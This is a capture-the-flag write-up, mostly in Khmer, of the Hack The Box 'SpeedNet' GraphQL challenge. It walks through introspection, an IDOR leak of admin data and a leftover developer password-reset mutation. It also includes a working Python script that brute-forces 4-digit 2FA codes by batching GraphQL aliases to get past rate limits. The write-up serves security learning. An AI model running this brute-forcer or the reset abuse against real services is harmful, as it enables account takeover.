---
title: "SpeedNet — HTB Web Challenge"
date: 2026-08-02
author: chmakorkrich
lang: km
categories:
  - [ctf]
  - [htb]
description: "ដោះស្រាយ GraphQL challenge តាម dev backdoor, password reset និង brute force 2FA OTP ដោយប្រើ alias batching។"
tags:
  - htb
  - ctf
  - graphql
  - web
cover: /assets/img/cover/speednet.jpg
---

នេះជា web challenge របស់ Hack The Box ដែលខ្ញុំគិតថាគួរឱ្យចាប់អារម្មណ៍ និងស្រដៀង Real engagement។

លំហាត់នេះមិនផ្ដល់ source code ទេ។ យើងត្រូវស្វែងយល់អំពី app តាមអ្វីដែលវាបង្ហាញ និង request/response របស់វា។

about challenge៖
![](/assets/img/images/speednet-1.webp)

> Challenge នេះទទួលបាន Rating 4.7/5។ 

## ចាប់ផ្ដើម

Challenge នេះប្រើ GraphQL។
![](/assets/img/images/speednet-2.webp)
ពេលបើកគេហទំព័រ យើងឃើញទំព័រដូចក្នុងរូប ជាផ្ទៃ Login របស់ Challenge។

មាន endpoint `/emails/` ដែលអាចប្រើជា mailbox ភ្ជាប់ជាមួយ email សម្រាប់ចុះឈ្មោះ។
![](/assets/img/images/speednet-3.webp)
យើងទទួលបាន email `test@email.htb`។

ខ្ញុំប្រើប្រាស់ Burp Suite ដើម្បី intercept request ខណៈកំពុង explore application។
![](/assets/img/images/speednet-4.webp)
ក្រោយចុះឈ្មោះ ខ្ញុំឃើញថា app ប្រើ GraphQL តាម endpoint `/graphql`។ GraphQL អនុញ្ញាតឱ្យ query និង mutation តាម endpoint មួយ។ បើចង់រៀនបន្ថែម អាចមើល PortSwigger Learning Path។ [GraphQL's Portswigger](https://portswigger.net/web-security/graphql)

ក្រោយ login ខ្ញុំទទួលបាន JWT token សម្រាប់ session។
![](/assets/img/images/speednet-5.webp)
នៅក្នុង token មាន claim `userId` តែមួយដែលគួរឱ្យចាប់អារម្មណ៍។ ខ្ញុំទុកវាសិន ហើយទៅពិនិត្យ introspection។ Introspection នៅក្នុង GraphQL បើសិនជាវា enabled យើងអាច Query យក Schema ទាំងមូលរបស់ GraphQL API របស់ application បាន។

## Introspection
Burp Suite មានមុខងារមកស្រាប់ ដែលអាចបង្កើត introspection query ឱ្យបានក្នុង ពីរបី click៖
![](/assets/img/images/speednet-6.webp)
Response មានទិន្នន័យច្រើន។ ជំនួសឱ្យការអាន raw JSON ទាំងមូល ខ្ញុំប្រើ GraphQL visualizer ដើម្បីមើល schema ឱ្យងាយយល់។

GraphQL Visualizer៖ https://apis.guru/graphql-voyager/
![](/assets/img/images/speednet-7.webp)
ក្នុង schema ខ្ញុំឃើញ query `userProfile`។ គំនិតដំបូងរបស់ខ្ញុំពេលនោះគឺសាកល្បង IDOR vulnerability។
## Schema — Queries

| Field | Args | Return |
| ---------------- | -------------- | ------------- |
| `userProfile`    | `userId: Int!` | `User`        |
| `currentInvoice` | —              | `Invoice`     |
| `invoiceHistory` | `limit: Int`   | `[Invoice]`   |
| `dataUsageStats` | `days: Int`    | `[DataPoint]` |

![](/assets/img/images/speednet-8.webp)
ក្រោយ login app បញ្ជូនខ្ញុំទៅ profile page។ ក្នុង Burp request ខ្ញុំឃើញ៖

![](/assets/img/images/speednet-9.webp)
Request body ផ្ញើ variable `userId` ហើយទទួលព័ត៌មានរបស់ user នោះ។

ខ្ញុំផ្ញើ request ទៅ Repeater ហើយប្ដូរ `userId` ទៅ `1`។ វាផ្ដល់ព័ត៌មាន admin។ ប៉ុន្តែព័ត៌មាននេះមិនទាន់គ្រប់គ្រាន់សម្រាប់ចូល account admin ទេ។ ខ្ញុំបន្តរក mutation ដើម្បីស្វែងរកផ្លូវបន្ថែម។

Admin ក៏មាន 2FA enabled ផងដែរ។![](/assets/img/images/speednet-10.webp)

## Mutations
ខ្ញុំត្រឡប់ទៅកាន់ introspection response ក្នុង Burp ហើយមើលបន្ត។
![](/assets/img/images/speednet-11.webp)
ខ្ញុំឃើញ mutation មួយដែលមើលទៅដូចជា function សម្រាប់ developer។ វាទទួល email ជា input។ ដោយសារខ្ញុំដឹង email របស់ admin ខ្ញុំសាកមើលថាអាច reset password បានទេ។

បញ្ហានេះអាចកើតមានឡើងជារឿយៗនៅក្នុង Real world ជាក់ស្ដែងដែល Developers បានបង្កើត Function ពិសេសសម្រាប់ Developers ផ្ទាល់នៅក្នុង Development Stage យ៉ាងណាមិញការធ្វេសប្រហែស ភ្លេចបិទមុខងារពិសេសទាំងនេះនៅពេលដាក់ក្នុង Production។ 

mutations ទាំងអស់ដែលប្រមូលបាន៖

| Field | Args | Return |
|---------------------|----------------------------------|----------------|
| `register`          | `input: RegisterInput!`          | `AuthResponse` |
| `login`             | `email!`, `password!`            | `AuthResponse` |
| `updateProfile`     | `input: ProfileInput!`           | `User`         |
| `forgotPassword`    | `email!`                         | `String`       |
| `devForgotPassword` | `email!`                         | `String`       |
| `resetPassword`     | `token!`, `newPassword!`         | `String`       |
| `verifyTwoFactor`   | `token!`, `otp!`                 | `AuthResponse` |
| `resendOTP`         | `token!`                         | `Boolean`      |

មុនសាកលើ admin ខ្ញុំប្រើ `test@email.htb` ដើម្បីស្វែងយល់ពី endpoint និងទម្រង់ password reset។
![](/assets/img/images/speednet-12.webp)

ខ្ញុំដឹងថា app ប្រើ `/reset-password?token=<token>`។

ខ្ញុំប្រើ GraphQL tab ក្នុង Burp ហើយទទួលបាន reset token របស់ admin។
![](/assets/img/images/speednet-13.webp)
ខ្ញុំដាក់ token របស់ admin ជំនួស៖
![](/assets/img/images/speednet-14.webp)
ខ្ញុំអាចកំណត់ password ថ្មីឱ្យ admin user បាន។ បន្ទាប់មកខ្ញុំសាក login ដោយប្រើប្រាស់ password ថ្មីដែលបាន set អោយ admin user។
![](/assets/img/images/speednet-15.webp)

ឥលូវនេះនៅសល់ឧបសគ្គមួយទៀតគឺ៖ 2FA។ ដំបូងខ្ញុំសាកបិទវាតាម mutation `updateProfile` ប៉ុន្តែមិនបាន ព្រោះ mutation នេះយក `userId` ពី JWT ហើយខ្ញុំមិនអាច forge JWT បាន ដោយសារតែ JWT ត្រូវបាន signed ដោយ secret។

![](/assets/img/images/speednet-16.webp)

ផ្លូវនោះមិនបានផល។ ខ្ញុំចាប់ផ្ដើមគិតពី brute force  attack ប៉ុន្តែត្រូវដឹងប្រវែង OTP ជាមុន។ 

ខ្ញុំបានបើក 2FA លើ account សាកល្បងដែលយើងបានបង្កើត ហើយឃើញថា OTP មាន 4 ខ្ទង់។

![](/assets/img/images/speednet-17.webp)
ខ្ញុំបានអានពី GraphQL aliases ក្នុង PortSwigger។ វាអាចផ្ញើការសាក OTP ច្រើនក្នុង request មួយ ហើយជួយជៀស rate limit ក្នុងការផ្ញើ requests ផងដែរ។
## Brute Force OTP
ខ្ញុំចាប់ផ្ដើមសាក OTP។

មុនសរសេរ script ខ្ញុំពិនិត្យដំណើរការ login និង OTP៖
![](/assets/img/images/speednet-18.webp)
ក្រោយ login response បង្ហាញ 2FA token។ ខ្ញុំសាកបញ្ចូល OTP ខុសមួយ ដើម្បីមើល response និងទម្រង់ request។

![](/assets/img/images/speednet-19.webp)
ការផ្ទៀងផ្ទាត់ OTP ទទួល variable ពីរ៖ `token` ពី login response និង `otp` ដែលខ្ញុំត្រូវសាក។

ខ្ញុំសរសេរ script ខ្លីមួយសម្រាប់សាក OTP ក្នុង lab នេះ៖

**អ្វីដែលត្រូវមាន៖**
1. URL
2. Token ពី login response
3. ចំនួនសាកក្នុងមួយ batch (default: 200)
4. លេខ OTP ចាប់ផ្ដើម និងចុងក្រោយ (ឧទាហរណ៍ 0000–9999)

```python
#!/usr/bin/env python3
# Simple GraphQL OTP brute forcer using aliases
# Usage: python3 otp_brute.py <url> <token> [batch] [start] [end]
# Author: chmakorkrichh

import sys
import json
import requests


def main():
    if len(sys.argv) < 3:
        print("Usage: python3 otp_brute.py <url> <token> [batch] [start] [end]")
        return

    url = sys.argv[1]
    token = sys.argv[2]
    batch = int(sys.argv[3]) if len(sys.argv) > 3 else 200
    start = int(sys.argv[4]) if len(sys.argv) > 4 else 0
    end = int(sys.argv[5]) if len(sys.argv) > 5 else 10000

    headers = {"Content-Type": "application/json"}

    for base in range(start, end, batch):
        fields = []
        for i in range(base, min(base + batch, end)):
            otp = "%04d" % i
            fields.append('a%s: verifyTwoFactor(token: "%s", otp: "%s") { token }' % (otp, token, otp))

        query = "mutation { %s }" % " ".join(fields)
        body = {"query": query}

        try:
            r = requests.post(url, json=body, headers=headers, timeout=60)
            data = r.json()
        except Exception as e:
            print("[!] request error: %s" % e)
            continue

        if not data or "data" not in data:
            print("[!] bad response: %s" % str(data)[:200])
            continue

        for key, val in data["data"].items():
            if val is not None:
                print("[+] OTP found: %s" % key[1:])
                print("[+] Token: %s" % val.get("token"))
                return

        print("[*] tried %d - %d" % (base, min(base + batch, end)))

    print("[-] no OTP found in range")


if __name__ == "__main__":
    main()
```
ខ្ញុំដំណើរការ script ដើម្បីចាប់ផ្ដើមសាក OTP៖
![](/assets/img/images/speednet-20.webp)

ក្រោយទទួលបាន JWT របស់ admin ខ្ញុំប្រើវាបិទ 2FA រួច login ក្នុង browser ម្ដងទៀត ដើម្បីរក flag។
![](/assets/img/images/speednet-21.webp)
ពេល login លើកនេះ app លែងជាប់ OTP។

Flag ស្ថិតក្នុង Invoice History៖![](/assets/img/images/speednet-22.webp)

Challenge ត្រូវបានដោះស្រាយ។ សូមអរគុណសម្រាប់ការអាន!
